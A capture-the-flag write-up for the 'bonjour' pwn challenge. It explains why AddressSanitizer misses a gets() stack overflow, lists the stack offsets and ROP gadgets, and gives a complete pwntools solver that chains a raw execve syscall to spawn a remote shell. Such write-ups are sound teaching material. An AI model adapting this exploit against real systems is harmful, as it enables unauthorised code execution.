# bonjour

**Category:** pwn · **Target:** `nc pwn.securinets.tn 9005`

## TL;DR
`gets()` overflows a 48-byte stack buffer. The binary is built with AddressSanitizer, but ASan does not see the overflow, and its statically linked runtime supplies every gadget needed for `execve("/bin/sh", 0, 0)`.

## Source
```c
int main(){
    setup();
    char inp[0x30];
    gets(inp);
    return 1;
}
```

## Protections
| Check | Result |
|---|---|
| Canary | none |
| NX | on |
| PIE | off (0x400000) |
| RELRO | partial |
| ASan / UBSan | present |

## Why ASan does not help
ASan poisons redzones around `inp` in shadow memory, but only instrumented code and intercepted libc functions check them. The binary has no `__interceptor_gets`: it calls glibc's `gets` through the PLT, which writes straight past the redzone. `main` then returns without inspecting it.

## Stack layout
`main` does `and rsp, -32` after `push rbp`. The buffer is at `rsp+0x40` and `rsp = (rbp & ~31) - 0xc0`, so the distance from the buffer to saved RBP is:

- `0x80` if `rbp % 32 == 0`
- `0x90` if `rbp % 32 == 16`

ASLR picks between the two, so the return address is at `buf+0x88` or `buf+0x98`.

## Gadgets
| Address | Instruction |
|---|---|
| `0x41db8c` | `pop rdi; ret` |
| `0x41d7e0` | `pop rsi; ret` |
| `0x464c02` | `pop rdx; ret` |
| `0x42091e` | `pop rax; ret` |
| `0x468649` | `syscall` |
| `0x41c130` | `gets@plt` |

## Exploitation
1. Overflow up to saved RBP, then call `gets(0x526800)` to store `/bin/sh`.
2. Call `execve(0x526800, 0, 0)` with a raw syscall (`rax = 59`).

## Solver
```python
from pwn import*
context.arch="amd64"
import shutil
context.terminal = [shutil.which('kitty'), 'sh', '-c']
b="./main"
#l = libc = ELF("./libc.so.6")
elf = e = context.binary = ELF(b)
DEBUG=0 # 0 remote , 1 local , 2 local + gdb
nc="nc pwn.securinets.tn 9005"
r=nc.split(" ")
if DEBUG==1:
    p=process(b)
elif DEBUG==2:
    p=gdb.debug(b,"""
    b* main + 158
    c
    """)
else:
    p=remote(r[1],int(r[2]),ssl=False)



# Build a raw syscall: load rax, rdi, rsi, rdx, then `syscall`
def sys(rax,rdi,rsi,rdx):
    return p64(poprax)+p64(rax)+p64(poprdi)+p64(rdi)+p64(poprsi)+p64(rsi)+p64(poprdx)+p64(rdx)+p64(syscall)


# Distance from inp to saved RBP (when rbp % 32 == 0)
offset= 0x80


# Gadgets from the statically linked ASan runtime (no PIE)
poprax = 0x000000000042091e
poprdx=0x0000000000464c02
poprsi=0x000000000041d7e0
poprdi=0x000000000041db8c
syscall = 0x0000000000468649

# gets@plt, used to read a second input
got = 0x41c130

# Fixed writable address (inside .data)
bss = 0x526800



# padding | saved RBP | gets(bss) | execve(bss, 0, 0)
payload = b"a"*offset + p64(bss) + p64(poprdi) + p64(bss) +p64(got) +sys(59,bss,0,0)

# First input: overflow through gets()
p.sendline(payload)



# Second input: read by our gets(bss) call
p.sendline(b"/bin/sh\x00")


p.interactive()
```

